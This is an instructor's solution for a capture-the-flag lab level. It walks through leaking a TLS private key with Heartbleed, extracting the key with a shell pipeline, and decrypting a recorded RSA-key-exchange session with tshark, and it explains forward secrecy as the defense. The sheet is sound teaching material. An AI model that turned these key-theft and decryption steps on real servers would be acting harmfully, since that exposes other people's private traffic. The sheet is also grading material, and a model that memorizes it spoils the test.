# Solution — Level 4 (instructor reference)

> Keep out of player hands. Reference path + root cause for grading and the report.

## Intended path
1. `docker compose up --build` brings up the lab. At boot the `vulnerable`
   entrypoint:
   - generates this boot's RSA keypair (same key as level 2),
   - stands up a **throwaway** TLS server on a private port (4434) using that key,
     forced onto `AES128-SHA` (`TLS_RSA_WITH_AES_128_CBC_SHA` — RSA key exchange,
     no forward secrecy), while `tcpdump` records the loopback traffic,
   - has a victim client send `GET /account?corp_secret=<LAB_FLAG_L4>` over that
     TLS connection, then kills the throwaway server. The result is written to
     `/share/flag4.pcap` and published by the portal at `/flag4.pcap`.
   The throwaway server is gone before the main `:4433` server starts, so
   `LAB_FLAG_L4` never lives in the heap you can Heartbleed — it exists only
   inside the encrypted capture.
2. Player leaks the private key with Heartbleed (the level-2 primitive) and
   carves it out of the raw over-read, reversing the `~`/`_` single-line encoding:
   ```bash
   tr -c '[:print:]' '\n' < leak.bin \
     | grep -oE 'keypem=-----BEGIN_PRIVATE_KEY-----[^ ]*-----END_PRIVATE_KEY-----' | head -1 \
     | sed 's/^keypem=//' | tr '~_' '\n ' > server.key
   ```
3. Player downloads `http://localhost:8090/flag4.pcap`.
4. Player decrypts with the key. tshark ships in the attacker image, so route
   it through `docker compose run` (folder-name independent — no host install):
   ```bash
   docker compose run --rm -v "$PWD:/data" -w /data attacker \
     tshark -r flag4.pcap -o 'uat:rsa_keys:"server.key",""' -d tcp.port==4434,tls \
     -Y http.request -T fields -e http.request.uri
   # /account?corp_secret=CTF_FLAG{...}
   ```
   `-d tcp.port==4434,tls` tells tshark the captured port is TLS; the `uat:rsa_keys`
   option loads the RSA private key. Because the handshake used RSA key exchange,
   the key decrypts the pre-master secret and therefore the whole session.

## Root cause / what it teaches
A stolen TLS private key is not just a one-time loss — with a **non-forward-secret
cipher** (RSA key exchange) it retroactively decrypts **any recorded session**
that used it. This is the real-world reason Heartbleed was a five-alarm fire:
attackers who had been passively logging traffic could decrypt it all once they
leaked the key. The defensive lesson is **forward secrecy**: an ECDHE/DHE cipher
derives a per-session secret the server key cannot reconstruct, so a later key
compromise leaves old recordings unreadable. (Try re-running the capture with an
ECDHE cipher — the same key no longer decrypts it.)

## Verifying the flag
The real flag is `LAB_FLAG_L4` in the gitignored `shared/secrets.env`. It is only
recoverable by decrypting `flag4.pcap`, which requires the leaked private key, so
`./ctf.sh submit attack-04 <flag>` grading proves the player both stole the key
and used it to break the recorded session.

## Notes for the instructor
- Needs `tcpdump` in the `vulnerable` image (capture) and `tshark` in the
  `attacker` image (decrypt); both are installed by their Dockerfiles.
- The throwaway capture server MUST use `-WWW` (or `-www`): a plain echo-mode
  `s_server` resets the handshake when its stdin is not a tty, producing a
  truncated, undecryptable pcap.
- The capture adds a few seconds to the vulnerable server's boot (the healthcheck
  start-period/retries absorb it).
